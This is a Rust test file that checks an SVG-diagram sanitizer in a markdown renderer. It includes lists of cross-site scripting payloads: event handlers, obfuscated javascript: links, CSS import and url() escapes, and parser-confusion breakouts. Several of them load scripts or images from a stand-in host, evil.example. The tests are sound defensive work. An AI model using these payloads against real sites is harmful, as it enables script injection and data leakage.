//! What the hand-drawn blocks publish, read back with an HTML parser: the page a browser would build is what must be safe,
//! not the text the cleaner wrote.

use std::sync::LazyLock;

use proptest::prelude::*;
use scraper::{Html, Selector};

use super::*;
use crate::{MarkdownRenderer, NoLinkTargets, Rendered, Renderer};

fn render(markdown: &str) -> Rendered {
    static RENDERER: LazyLock<MarkdownRenderer> = LazyLock::new(MarkdownRenderer::new);
    RENDERER.render(markdown, &NoLinkTargets)
}

fn published(svg: &str) -> Publishable {
    publishable(svg).expect("a readable drawing")
}

/// What in `html` a browser could run, or load from elsewhere.
fn active_parts(html: &str) -> Vec<String> {
    let page = Html::parse_fragment(html);
    let all = Selector::parse("*").expect("a selector");
    let mut found = Vec::new();
    for element in page.select(&all) {
        let name = element.value().name().to_ascii_lowercase();
        if matches!(
            name.as_str(),
            "script"
                | "iframe"
                | "object"
                | "embed"
                | "foreignobject"
                | "image"
                | "img"
                | "a"
                | "link"
                | "meta"
                | "base"
        ) {
            found.push(format!("<{name}>"));
        }
        if name == "style" && !safe_css(&element.text().collect::<String>(), Loads::Nothing) {
            found.push("<style>".to_owned());
        }
        for (key, value) in element.value().attrs() {
            let key = key.to_ascii_lowercase();
            let address: String = value
                .chars()
                .filter(|c| !c.is_whitespace() && !c.is_control())
                .collect::<String>()
                .to_ascii_lowercase();
            let elsewhere = key.ends_with("href") && !address.starts_with('#');
            let animated = key == "attributename" && !animatable(value);
            if key.starts_with("on")
                || elsewhere
                || animated
                || !key.starts_with("data-")
                    && !key.starts_with("aria-")
                    && (address.contains("javascript:") || address.contains("url(h"))
            {
                found.push(format!("{key}={value}"));
            }
        }
    }
    found
}

const ATTACKS: [&str; 16] = [
    r#"<svg viewBox="0 0 9 9" onload="alert(1)"><g/></svg>"#,
    r#"<svg><script>alert(1)</script></svg>"#,
    r#"<svg><script href="https://evil.example/a.js"/></svg>"#,
    r#"<svg><foreignObject><img src="x" onerror="alert(1)"/></foreignObject></svg>"#,
    r#"<svg><a href="javascript:alert(1)"><text>x</text></a></svg>"#,
    r#"<svg><a xlink:href="java&Tab;script&colon;alert(1)"><text>x</text></a></svg>"#,
    r##"<svg><a href="#a"><animate attributeName="href" values="javascript:alert(1)"/><text>x</text></a></svg>"##,
    r#"<svg><rect><set attributeName="onclick" to="alert(1)"/></rect></svg>"#,
    r#"<svg><image href="https://evil.example/?q=draft"/></svg>"#,
    r#"<svg><use href="data:image/svg+xml;base64,PHN2Zy8+#a"/></svg>"#,
    r#"<svg><style>@import "https://evil.example/a.css";</style><rect/></svg>"#,
    r#"<svg><style>&commat;import "https://evil.example/a.css";</style><rect/></svg>"#,
    r#"<svg><style>rect{fill:u\72l(https://evil.example/a)}</style><rect/></svg>"#,
    r#"<svg><style><![CDATA[</style><img src=x onerror=alert(1)>]]></style><rect/></svg>"#,
    r#"<svg><title><style><img src="</style><img src=x onerror=alert(1)>"/></style></title></svg>"#,
    r#"<svg><g data-a"><img/src/onerror=alert(1)>="x"/></svg>"#,
];

#[test]
fn nothing_that_runs_or_loads_is_left_by_any_block_that_holds_a_drawing() {
    for attack in ATTACKS {
        for markdown in [
            format!(":::diagram \"A drawing\"\n{attack}\n:::"),
            format!(":::svg\n{attack}\n:::"),
            format!(":::safe-svg\n{attack}\n:::"),
            format!(":::diagram-sequence\n:::step \"One\"\n{attack}\n:::\n:::"),
            format!(":::callout \"Inside\"\n:::diagram\n{attack}\n:::\n:::"),
        ] {
            let page = render(&markdown);
            assert_eq!(active_parts(&page.html), Vec::<String>::new(), "{markdown}");
            assert!(!page.diagnostics.is_empty(), "silent about {markdown}");
        }
    }
}

#[test]
fn a_preview_frame_of_an_animated_drawing_is_safe_too() {
    let drawing = r#"<svg viewBox="0 0 9 9" onload="alert(1)"><rect id="box" width="5" height="5" onclick="alert(1)"/><script>alert(1)</script></svg>"#;
    let steps =
        serde_json::from_str(r#"{"steps":[{"do":"show","targets":["box"]}]}"#).expect("a spec");
    let compiled = choreo::compile(drawing, &steps).expect("compiled");
    for frame in &compiled.frames {
        assert_eq!(
            active_parts(&frame.svg),
            Vec::<String>::new(),
            "{}",
            frame.svg
        );
    }
    assert!(!compiled.block.contains("alert"), "{}", compiled.block);
}

#[test]
fn a_drawing_keeps_its_own_animation_class_names_and_labels() {
    let drawing = r#"<svg viewBox="0 0 9 9" xmlns="http://www.w3.org/2000/svg" role="group" aria-roledescription="chart">
<style>
.dot { animation: pulse 2s ease-out 3; transform-origin: center }
@keyframes pulse { 50% { opacity: .2 } }
@media (prefers-reduced-motion: reduce) { .dot { animation: none } }
</style>
<circle class="dot" cx="4" cy="4" r="2" style="mix-blend-mode: screen; stroke: url(#line)" data-role="Data: a point"/>
</svg>"#;
    let kept = published(drawing);
    assert_eq!(kept.svg, drawing);
    assert_eq!(kept.problems, Vec::<String>::new());
}

/// Listings in a drawing are laid out with spaces, and a space before a `<tspan>` is a space the reader sees.
#[test]
fn the_spaces_of_a_label_stay_where_they_were_drawn() {
    let drawing = r#"<svg viewBox="0 0 90 9">
<text xml:space="preserve" x="1" y="8">    let  x = <tspan fill="var(--acc)">1</tspan> <tspan>;</tspan></text>
</svg>"#;
    assert_eq!(published(drawing).svg, drawing);
}

#[test]
fn a_block_may_hold_several_drawings_and_says_what_stood_beside_them() {
    let two = published("<svg><rect/></svg>\n<svg><circle/></svg>");
    assert_eq!(two.svg, "<svg>\n<rect/>\n</svg>\n<svg>\n<circle/>\n</svg>");
    assert_eq!(two.problems, Vec::<String>::new());

    let beside = published("see: <svg><rect/></svg><p>words</p>");
    assert_eq!(beside.svg, "<svg>\n<rect/>\n</svg>");
    assert_eq!(beside.problems.len(), 2, "{:?}", beside.problems);
}

#[test]
fn a_drawing_that_cannot_be_read_is_not_shown_and_is_reported() {
    let page =
        render("Before.\n\n:::diagram \"Broken\"\n<svg><g onload=alert(1)></svg>\n:::\n\nAfter.");
    assert!(!page.html.contains("alert"), "{}", page.html);
    assert!(page.html.contains("After."), "{}", page.html);
    assert_eq!(page.diagnostics[0].line, 3);
    assert!(page.diagnostics[0].message.starts_with("`:::diagram`: "));
}

proptest! {
    /// Pieces of attacks and of good markup in any order: whatever the reader makes of them, the browser finds nothing active.
    #[test]
    fn no_arrangement_of_markup_gets_something_active_through(
        pieces in prop::collection::vec(prop::sample::select(PIECES.to_vec()), 0..14),
    ) {
        let soup = format!("<svg>{}</svg>", pieces.concat());
        if let Ok(drawing) = publishable(&soup) {
            prop_assert_eq!(active_parts(&drawing.svg), Vec::<String>::new(), "{}", drawing.svg);
        }
        let page = render(&format!(":::diagram\n{soup}\n:::")).html;
        prop_assert_eq!(active_parts(&page), Vec::<String>::new(), "{}", page);
    }
}

const PIECES: [&str; 26] = [
    "<g>",
    "</g>",
    "<text>",
    "</text>",
    "<title>",
    "</title>",
    "<style>",
    "</style>",
    "<![CDATA[",
    "]]>",
    "<!--",
    "-->",
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror=alert(1)/>",
    "<script>alert(1)</script>",
    "<foreignObject>",
    "</foreignObject>",
    "<rect fill=\"",
    "\"",
    "'",
    "/>",
    ">",
    "&lt;img src=x onerror=alert(1)&gt;",
    " data-x=",
    "<animate attributeName=\"on",
    "<math><mtext><table><mglyph><style>",
];

#[test]
fn a_drawing_for_a_phone_is_kept_apart_from_the_wide_one() {
    let both = published(
        r#"<svg class="mine" viewBox="0 0 640 80"><rect/></svg><svg data-for="phone" viewBox="0 0 372 200"><circle/></svg>"#,
    );
    assert!(
        both.svg.contains(r#"class="mine fig-wide""#),
        "{}",
        both.svg
    );
    let phone = both.phone.expect("the second drawing");
    assert!(
        phone.contains("<circle") && phone.contains(r#"class="fig-tall""#),
        "{phone}"
    );
    // Alone it is simply the drawing.
    let alone = published(r#"<svg data-for="phone" viewBox="0 0 372 200"><circle/></svg>"#);
    assert_eq!(alone.phone, None);
    assert!(alone.svg.contains("<circle"));
}

#[test]
fn a_drawing_for_a_phone_that_has_no_name_takes_the_wide_ones() {
    let named = |phone: &str| {
        let both = format!(
            r#"<svg viewBox="0 0 640 80"><title>Two queues</title><rect/></svg><svg data-for="phone" viewBox="0 0 372 200"{phone}</svg>"#
        );
        published(&both).phone.expect("the second drawing")
    };
    assert!(named("><circle/>").contains(r#"aria-label="Two queues""#));
    assert!(!named("><title>Stacked</title><circle/>").contains("Two queues"));
}

#[test]
fn a_picture_with_no_name_is_read_out_by_what_it_holds() {
    let role = |inside: &str| {
        let drawing = format!(r#"<svg viewBox="0 0 9 9" role="img">{inside}</svg>"#);
        published(&drawing).svg.contains("role=")
    };
    assert!(!role("<text>Queue</text>"));
    assert!(role("<title>A queue</title><text>Queue</text>"));
}

#[test]
fn a_tool_that_reads_the_picture_gets_the_first_one() {
    let block = ":::diagram\n<svg><svg/></svg>\n<svg data-for=\"phone\"><g/></svg>\n:::";
    let at = first_drawing(block).expect("a drawing");
    assert_eq!(&block[at], "<svg><svg/></svg>");
    assert_eq!(first_drawing("no drawing"), None);
}
